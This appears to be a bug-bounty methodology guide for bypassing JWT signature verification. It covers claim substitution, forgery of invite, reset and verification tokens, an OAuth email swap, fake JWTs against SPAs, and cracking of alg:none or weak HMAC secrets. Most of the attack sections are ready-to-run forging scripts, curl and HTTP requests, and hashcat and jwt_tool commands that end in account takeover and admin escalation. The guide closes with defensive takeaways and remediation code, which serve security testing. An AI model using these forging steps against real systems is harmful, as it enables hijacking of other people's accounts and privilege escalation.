# JWT Signature Verification Bypass

## Overview

JWT signature verification bypass covers family of vulnerabilities where server issues signed JWTs but fails to cryptographically validate signature on receipt — or where client-side enforcement of JWT validity is trivially circumvented. Across variants root cause is same: server trusts payload's claims without verifying that signature is valid for those claims.

Affected flows include session tokens, invite/email confirmation tokens, password reset links, OAuth-linked identity tokens, email verification links, and SPAs where API endpoints are entirely unauthenticated while authentication is enforced only by client-side JavaScript.

Successful exploitation enables full account takeover (ATO), privilege escalation via role claim manipulation, and sometimes mass ATO across every account in application.

Severity: **P1** — Authentication bypass / account takeover.

---

## Indicators of Vulnerability

- JWTs appear in URL query parameters (`?token=`, `?verify=`, `?jwt=`, `?code=`), cookies, or `Authorization: Bearer` headers.
- Modifying any payload claim without touching signature still returns 200 / normal application response.
- Setting `"alg": "none"` and removing signature is accepted by server.
- application uses well-known default or weak HMAC secret (crackable with `hashcat -m 16500`).
- Error responses (e.g., failed login) leak user IDs, emails, or timestamps that appear as JWT payload fields.
- SPA applications redirect to SSO on page load — redirect is client-side JavaScript than server-enforced 401.
- API endpoints return data (user lists, config, tenant data) without `Authorization` header.
- JWT payload contains fields like `email`, `user_id`, `sub`, `id`, `role`, `admin`, `created_date`, `iat`.
- Invite/registration/password-reset flow returns timestamp or created-date alongside token — needed to forge tokens for other users.

Shared detection probe (safe, non-destructive):

```bash
# Decode any JWT received from the application
TOKEN="eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.signature"
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool

# Probe 1: modify a non-sensitive claim without re-signing
# Add "test":true to payload, keep original header + signature, resubmit
# If server returns 200 → signature not validated

# Probe 2: alg:none
NONE_HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_')
PAYLOAD=$(echo $TOKEN | cut -d. -f2)
echo "${NONE_HEADER}.${PAYLOAD}."  # No signature segment

# Probe 3: brute-force HMAC secret
hashcat -a 0 -m 16500 $TOKEN /usr/share/wordlists/rockyou.txt
# jwt_tool equivalent:
python3 jwt_tool.py $TOKEN -C -d /usr/share/wordlists/rockyou.txt
```

---

## Variant 1: Claim Substitution in Session Tokens (decode() vs verify())

### Context

Server issues session JWTs containing `user_id` (or `sub`) claim. Backend uses JWT library but calls `decode()` instead of `verify()` — or bypasses library and does manual base64 decode — meaning signature is never checked. Any token whose payload parses to valid JSON is accepted regardless of whether signature is correct.

### Step-by-Step Exploit

#### Step 1: Obtain victim's user ID

Attempt login with victim's email and wrong password. Some applications leak user ID in error response:

```http
POST /api/v1/login HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "victim@example.com", "password": "wrongpassword"}
```

```json
// Response — note: user_id returned despite failed authentication
{"error": "invalid credentials", "user_id": "12345"}
```

Other ID sources: `/api/v1/users` listing, IDOR on profile endpoints, invite API responses.

#### Step 2: Decode attacker's own JWT

```python
import base64, json

def b64url_decode(s):
    # Pad to multiple of 4 before decoding
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

def b64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

token = "eyJhbGciOiJIUzI1NiJ9.<payload>.<signature>"
header, payload, sig = token.split('.')
payload_data = json.loads(b64url_decode(payload))
print(payload_data)
# e.g. {"user_id": "999", "email": "attacker@attacker.com", "role": "user"}
```

#### Step 3: Modify claims to target victim

```python
payload_data['user_id'] = 12345        # victim's user ID
payload_data['email'] = 'victim@example.com'

# Re-encode — no valid signature needed
new_payload = b64url_encode(json.dumps(payload_data, separators=(',',':')).encode())
forged_token = f"{header}.{new_payload}.{sig}"  # keep original sig (server ignores it)
# Alternatively use empty sig: f"{header}.{new_payload}."
print(forged_token)
```

Or use jwt.io: paste token, edit payload fields, copy encoded result (even with "Invalid Signature" shown — server won't check).

#### Step 4: Use forged session token

```http
GET /api/v1/account/profile HTTP/1.1
Host: target.example.com
Authorization: Bearer <forged_token>
```

```http
# Or if JWT is stored in a cookie:
GET /dashboard HTTP/1.1
Host: target.example.com
Cookie: session=<forged_token>
```

Normal 200 response confirms server is using payload's claims without verifying signature.

### Role Escalation Sub-Variant

```python
# If payload contains a role/admin field, escalate privileges directly
payload_data['role'] = 'admin'
payload_data['is_admin'] = True
# Same re-encode process as above
```

### Tools

```bash
# jwt_tool tamper mode — interactive claim editing
python3 jwt_tool.py <token> -T

# jwt_tool alg:none attack
python3 jwt_tool.py <token> -X a

# Caido JWT Analyzer plugin: modify claims directly in the request editor
```

---

## Variant 2: No Verification on Invite/Email Confirmation Tokens

### Context

Invite and email confirmation flows generate one-time JWTs sent via email or returned in API responses. These tokens contain `email`, `id`/`user_id`, and sometimes `created_date`/`iat`. Server validates `created_date` timestamp but not signature. Attacker invites themselves, captures token and timestamp from API response, then modifies payload to target any other user whose invite details are visible (from user listings, API responses, or by triggering invite as admin).

### Step-by-Step Exploit

#### Step 1: Invite yourself and capture JWT and timestamp

```http
POST /api/v1/invite HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "attacker@attacker.com"}
```

```json
// Response — save the token and created_date
{
  "token": "eyJhbGciOiJIUzI1NiJ9.eyJlbWFpbCI6ImF0dGFja2VyQGF0dGFja2VyLmNvbSIsImlkIjoiMTIzIiwiY3JlYXRlZF9kYXRlIjoiMTU4NTkwMDAwMCJ9.signature",
  "created_date": "1585900000"
}
```

Decoded payload:
```json
{"email": "attacker@attacker.com", "id": "123", "created_date": "1585900000"}
```

#### Step 2: Invite or identify target and capture their created_date

```http
POST /api/v1/invite HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "admin@target.example.com"}
```

```json
// Response reveals the target's ID and timestamp
{"id": "456", "created_date": "1585900100"}
```

#### Step 3: Forge confirmation token

```python
import base64, json

def b64url_decode(s):
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

def b64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

# Original attacker token
token = "eyJhbGciOiJIUzI1NiJ9.<attacker_payload>.<sig>"
header, payload, sig = token.split('.')

payload_data = json.loads(b64url_decode(payload))

# Swap to target user's details
payload_data['email'] = 'admin@target.example.com'
payload_data['id'] = '456'
payload_data['created_date'] = '1585900100'  # copy from invite response

new_payload = b64url_encode(json.dumps(payload_data, separators=(',',':')).encode())
forged_token = f"{header}.{new_payload}."  # empty signature
print(forged_token)
```

#### Step 4: Confirm target's email and set password

```http
GET /api/v1/confirm?token=<forged_token> HTTP/1.1
Host: target.example.com
```

If confirmation succeeds, proceed to set password for hijacked account:

```http
POST /api/v1/set-password HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"token": "<forged_token>", "password": "Attacker1!"}
```

#### Step 5: Password reset using same technique

```http
POST /api/v1/password-reset HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "attacker@attacker.com"}
```

Capture reset JWT, modify `id`/`sub` to target's ID, re-encode, submit to reset endpoint — new password set for target account.

### Notes

- Copy exact `created_date`/`iat` from API response; server may validate this field while ignoring signature.
- SSO integrations and support panel logins may accept same forged JWT, broadening attack surface.
- User IDs may be enumerable through IDOR on profile endpoints, user listing APIs, or error responses.

---

## Variant 3: Missing Verification with OAuth Identity Leak Chain

### Context

Application has two concurrent ATO vectors: JWT session tokens with no signature verification, and OAuth flow that trusts client-supplied email addresses without verifying them against IdP's response. User IDs are also leaked in failed-login error responses, providing identifier needed for JWT forgery.

### Sub-Variant A: JWT User ID Substitution

#### Step 1: Leak victim's user ID via failed login

```http
POST /api/v1/login HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "victim@example.com", "password": "wrongpassword"}
```

```json
// Server returns user_id even on authentication failure
{"error": "invalid credentials", "user_id": "12345"}
```

#### Step 2: Decode attacker's JWT, replace user_id

Use jwt.io or Python script from Variant 1. Replace `user_id` with `12345`.

#### Step 3: Replace session JWT

```http
GET /api/v1/account HTTP/1.1
Host: target.example.com
Authorization: Bearer <forged_token_with_victim_user_id>
```

### Sub-Variant B: OAuth Email Swap

#### Step 1: Initiate Google OAuth login flow

Proxy browser through Caido. Click "Login with Google", complete Google's auth as attacker.

#### Step 2: Intercept OAuth callback

Application's OAuth callback receives email from Google's token:

```http
POST /api/v1/auth/google/callback HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "attacker@gmail.com", "google_token": "ya29.xxx", "id": "attacker_google_id"}
```

#### Step 3: Swap email parameter

In Caido's Intercept tab, modify request before forwarding:

```http
POST /api/v1/auth/google/callback HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email": "victim@example.com", "google_token": "ya29.xxx", "id": "attacker_google_id"}
```

Server trusts client-supplied `email` field than extracting it from validated Google token — granting session access to victim's account.

### Reconnaissance Checklist

```bash
# Check JWT tokens at jwt.io for user identifiers in payload
# Attempt login with wrong password and inspect response for ID leaks
# Intercept OAuth flows and check if email/ID parameters are client-controlled
# Test if JWT signature is validated by modifying payload without re-signing
# Always test multiple auth mechanisms on the same target — JWT, OAuth, password reset
```

---

## Variant 4: Client-Side-Only Auth Enforcement in SPAs (Fake JWT)

### Context

React/Angular SPAs sometimes implement authentication exclusively in client-side JavaScript: login redirect fires on page load, and UI rendering is gated on presence and contents of JWT in session storage. Server-side APIs, however, perform no authentication checks — returning full data to any request, authenticated or not. Attacker can bypass JS redirect, construct fake JWT with arbitrary claims, store it in session storage, and access fully-rendered admin interface while all API calls succeed without valid signature.

### Step 1: Bypass Client-Side SSO Redirect

Some SPAs immediately redirect to SSO provider on load. To analyze application:

1. Open DevTools → Sources → find main bundle JS.
2. Locate redirect code (`window.location.href = ssoUrl` or MSAL redirect).
3. Use DevTools Overrides to serve modified copy with redirect commented out, or patch it in Sources panel.
4. Reload — React app loads without redirecting to SSO.

```javascript
// Find and comment out in Sources panel (or via Local Overrides):
// window.location.replace(loginUrl);  →  // window.location.replace(loginUrl);
// MSAL example:
// msalInstance.loginRedirect(loginRequest);  →  // (commented out)
```

### Step 2: Find Unauthenticated API Endpoints

With app loaded but no valid JWT, observe network requests in Network tab:

```bash
# From terminal — probe discovered endpoints without auth headers
for endpoint in /api/v1/users /api/v1/config /api/v1/organizations /api/v1/admin /api/v1/health; do
  curl -s -o /dev/null -w "%{http_code} $endpoint\n" https://target.example.com$endpoint
done
# A 200 response without Authorization header = unauthenticated API
```

Common unauthenticated endpoints that return exploitable data:

```http
GET /api/v1/users HTTP/1.1
Host: target.example.com
# Returns full user list including emails, IDs, and role assignments — no auth required
```

```bash
# Extract API base URLs from the JS bundle
grep -o '"https://[^"]*api[^"]*"' bundle.js
```

### Step 3: Construct Fake JWT

Use user data returned by unauthenticated API to build JWT that satisfies client-side checks:

```javascript
// JWT structure: base64url(header).base64url(payload).signature
// Client only parses payload contents — signature is never verified on the client

const header = btoa(JSON.stringify({ "alg": "RS256", "typ": "JWT" }))
    .replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');

const payload = btoa(JSON.stringify({
    "sub": "admin-user-id-from-api",          // ID obtained from unauthenticated /api/v1/users
    "email": "admin@target.example.com",       // email from unauthenticated endpoint
    "roles": ["GlobalAdmin", "Administrator"], // roles seen in user list
    "exp": Math.floor(Date.now() / 1000) + 86400,  // 24h expiry
    "iat": Math.floor(Date.now() / 1000)
})).replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');

const fakeJWT = `${header}.${payload}.fakesignature`;  // signature ignored by server

// Identify where the app stores its token (Application tab → Storage):
sessionStorage.setItem('msal.idtoken', fakeJWT);       // MSAL (Azure)
localStorage.setItem('@@auth0spajs@@::clientid', fakeJWT);  // Auth0
// Also check Redux store, React context (React DevTools)
```

```javascript
// Check all common storage locations in browser console
sessionStorage.getItem('msal.idtoken')
localStorage.getItem('@@auth0spajs@@::...')
document.cookie
```

### Step 4: Test with Fake/Expired/alg:none JWTs Against APIs

```bash
# Test 1: fake JWT — arbitrary payload, fake signature
FAKE_JWT="eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ0ZXN0IiwiZXhwIjo5OTk5OTk5OTk5fQ.fakesig"
curl -H "Authorization: Bearer $FAKE_JWT" https://target.example.com/api/v1/admin/users

# Test 2: alg:none — no signature segment
NONE_JWT="eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiIsInJvbGVzIjpbImFkbWluIl19."
curl -H "Authorization: Bearer $NONE_JWT" https://target.example.com/api/v1/admin/users

# Test 3: expired JWT — server should reject but may not check expiry either
# Modify exp claim to past timestamp, re-encode, test
```

### Step 5: Load Admin UI

With fake JWT stored in session storage and redirect patched:

1. Reload app — client-side code reads JWT, parses payload, and renders admin interface.
2. Trigger admin operations (user management, data export, config changes) — all API calls succeed.
3. APIs are completely unauthenticated — they don't inspect JWT at all.

### Common SPA Authentication Anti-Patterns

| Mistake | Consequence |
|---------|-------------|
| No server-side JWT validation | Any token (fake/expired) grants access |
| JWT signature not verified server-side | Attacker crafts arbitrary claims |
| API endpoints completely unauthenticated | Auth bypass via direct API calls |
| User data in unauthenticated endpoints | Enables targeted fake JWT construction |
| `alg: none` accepted | Signature can be omitted entirely |
| Client-side redirect as only auth gate | Redirect is trivially commented out in DevTools |

---

## Variant 5: Email Verification Link JWT Bypass (alg:none or Weak Secret)

### Context

After signup application sends JWT-based email verification link. Token is standard three-segment JWT (`xxx.yyy.zzz`) embedded in URL (`?token=`, `?verify=`). Server either accepts `alg:none` (no signature required) or uses weak/default HMAC secret that can be brute-forced, allowing attacker to forge verification token for any email address.

### Key Indicators

- Verification/reset links contain three base64-encoded segments separated by dots.
- URL parameters named `token`, `verify`, `jwt`, `code` with JWT-like value.
- Applications using default or weak Flask/Django/Node JWT secrets.
- JWT payload contains `email`, `user_id`, `sub`, or `aud` fields.

### Step-by-Step Exploit

#### Step 1: Capture verification link

Complete signup with attacker-controlled email. Extract JWT from verification link received by email.

#### Step 2: Decode all segments

```bash
TOKEN="eyJhbGciOiJIUzI1NiJ9.eyJlbWFpbCI6ImF0dGFja2VyQGV4YW1wbGUuY29tIn0.signature"

# Decode header
echo $TOKEN | cut -d. -f1 | base64 -d 2>/dev/null | python3 -m json.tool

# Decode payload
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool
# e.g. {"email": "attacker@example.com", "user_id": 123}
```

#### Step 3a: alg:none bypass

```bash
# Build forged token with alg:none
NONE_HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_')
# Build modified payload
FORGED_PAYLOAD=$(echo -n '{"email":"victim@example.com","user_id":456}' | base64 | tr -d '=' | tr '+/' '-_')
# No signature segment
FORGED_TOKEN="${NONE_HEADER}.${FORGED_PAYLOAD}."

# Submit to verification endpoint
curl "https://target.example.com/api/v1/verify?token=${FORGED_TOKEN}"
```

#### Step 3b: Weak secret brute-force

```bash
# hashcat — GPU-accelerated HMAC-SHA256 JWT cracking
hashcat -a 0 -m 16500 $TOKEN /usr/share/wordlists/rockyou.txt
# Also try common defaults: 'secret', 'password', 'jwt_secret', app name

# jwt_tool — dictionary attack
python3 jwt_tool.py $TOKEN -C -d /usr/share/wordlists/rockyou.txt

# Once secret is known, forge a token for the victim's email:
python3 jwt_tool.py $TOKEN -T -S hs256 -p "cracked_secret"
# Tamper interactively, then sign with the known secret
```

#### Step 3c: Modify payload without re-signing (if server skips validation)

```python
import base64, json, hmac, hashlib

def b64url_decode(s):
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

def b64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

token = "eyJhbGciOiJIUzI1NiJ9.<payload>.<signature>"
header, payload, sig = token.split('.')

payload_data = json.loads(b64url_decode(payload))
payload_data['email'] = 'victim@example.com'   # target account
payload_data['user_id'] = 456

new_payload = b64url_encode(json.dumps(payload_data, separators=(',',':')).encode())
forged_token = f"{header}.{new_payload}.{sig}"  # original sig — server may not check
```

#### Step 4: Submit forged verification token

```http
GET /api/v1/verify?token=<forged_token> HTTP/1.1
Host: target.example.com
```

200 / "Email verified" response confirms bypass. Victim's account is now verified (and optionally accessible) without victim having clicked link.

### Additional Testing with jwt_tool

```bash
# Decode and display all claims
python3 jwt_tool.py $TOKEN

# Tamper mode — interactive editing of all claims
python3 jwt_tool.py $TOKEN -T

# alg confusion / algorithm substitution attacks
python3 jwt_tool.py $TOKEN -X a   # alg:none
python3 jwt_tool.py $TOKEN -X k   # HMAC key confusion (RS256→HS256)

# CyberChef: From Base64 (URL-safe) on each segment for manual inspection
```

---

## Validation and Impact Demonstration

### Confirming Signature Bypass (Safe Probe)

```bash
TOKEN="<any_JWT_from_the_application>"

# Decode and modify a harmless claim
HEADER=$(echo $TOKEN | cut -d. -f1)
PAYLOAD_B64=$(echo $TOKEN | cut -d. -f2)
SIG=$(echo $TOKEN | cut -d. -f3)

PAYLOAD_JSON=$(echo $PAYLOAD_B64 | base64 -d 2>/dev/null)
# Add a probe field — does not change identity-relevant claims
MODIFIED_JSON=$(echo $PAYLOAD_JSON | python3 -c "
import sys, json
d = json.load(sys.stdin)
d['__probe__'] = True   # harmless extra field
print(json.dumps(d, separators=(',',':')))
")
NEW_PAYLOAD=$(echo -n "$MODIFIED_JSON" | base64 | tr -d '=' | tr '+/' '-_')
PROBE_TOKEN="${HEADER}.${NEW_PAYLOAD}.${SIG}"

# If server returns 200 with probe token → signature not validated
curl -s -o /dev/null -w "%{http_code}" \
     -H "Authorization: Bearer $PROBE_TOKEN" \
     https://target.example.com/api/v1/account
# 200 = VULNERABLE; 401/403 = signature is validated
```

### Demonstrating ATO Impact

```bash
# After confirming bypass: access victim profile
curl -H "Authorization: Bearer <forged_token_with_victim_id>" \
     https://target.example.com/api/v1/account/profile

# Access admin-only endpoint with forged admin role
curl -H "Authorization: Bearer <forged_token_with_admin_role>" \
     https://target.example.com/api/v1/admin/users

# For email confirmation bypass: confirm victim's account
curl "https://target.example.com/api/v1/confirm?token=<forged_confirmation_token>"
```

### SPA — Confirming Unauthenticated APIs

```bash
# Raw API call with no Authorization header
curl -i https://target.example.com/api/v1/users
# 200 with user data → API is unauthenticated

# Raw API call with deliberately invalid JWT
curl -i -H "Authorization: Bearer invalid.token.here" \
     https://target.example.com/api/v1/admin
# 200 → server never validates the token at all
```

---

## Key Takeaways

1. **Signature validation must happen server-side on every request.** Calling `decode()` instead of `verify()` in JWT libraries is single most common implementation mistake — it skips cryptographic check entirely.

2. **`alg: none` must be explicitly rejected.** Libraries that support `alg: none` must have it disabled. Always specify allowed algorithms: `jwt.verify(token, secret, { algorithms: ['HS256'] })`.

3. **Client-side auth enforcement is not auth enforcement.** JavaScript redirect or UI guard is trivially bypassed. Every API endpoint must independently verify JWT signature with server-held secret or public key.

4. **Weak or default HMAC secrets are trivially crackable.** JWT secrets must be long, random, and treated like passwords. Applications using framework defaults (`'secret'`, `'changeme'`, app name) are immediately vulnerable to `hashcat -m 16500`.

5. **Bind tokens to their purpose.** invite confirmation token must not work for password reset. Include `purpose`/`scope` claim and validate it server-side.

6. **Single-use enforcement.** Confirmation and password-reset JWTs must be invalidated after first use. Replay is often possible without this control.

7. **Do not return user IDs or timestamps in unauthenticated responses.** These details enable targeted token forgery for other users.

8. **Test all auth mechanisms independently.** JWT session tokens, OAuth callbacks, password-reset flows, email confirmation flows, and SPA API endpoints may each have independent validation failures. Finding one flaw does not preclude others.

### Remediation (Server-Side)

```javascript
// Node.js — correct JWT verification pattern
const jwt = require('jsonwebtoken');

app.use('/api', (req, res, next) => {
    const token = req.headers.authorization?.split(' ')[1];
    if (!token) return res.status(401).json({ error: 'Unauthorized' });

    try {
        // MUST call verify() not decode() — verify() checks the signature
        // Specify allowed algorithms explicitly to prevent alg confusion
        const decoded = jwt.verify(token, process.env.JWT_SECRET, {
            algorithms: ['HS256']  // or ['RS256'] for asymmetric — never omit this
        });
        req.user = decoded;
        next();
    } catch (err) {
        // Invalid signature, expired token, alg:none — all caught here
        return res.status(401).json({ error: 'Invalid token' });
    }
});
```

```python
# Python (PyJWT) — correct pattern
import jwt

def verify_token(token):
    try:
        # algorithms parameter prevents alg:none and alg confusion attacks
        payload = jwt.decode(
            token,
            SECRET_KEY,
            algorithms=["HS256"],   # explicitly whitelist — never use algorithms=None
            options={"verify_exp": True}
        )
        return payload
    except jwt.InvalidTokenError:
        raise AuthenticationError("Invalid token")
```
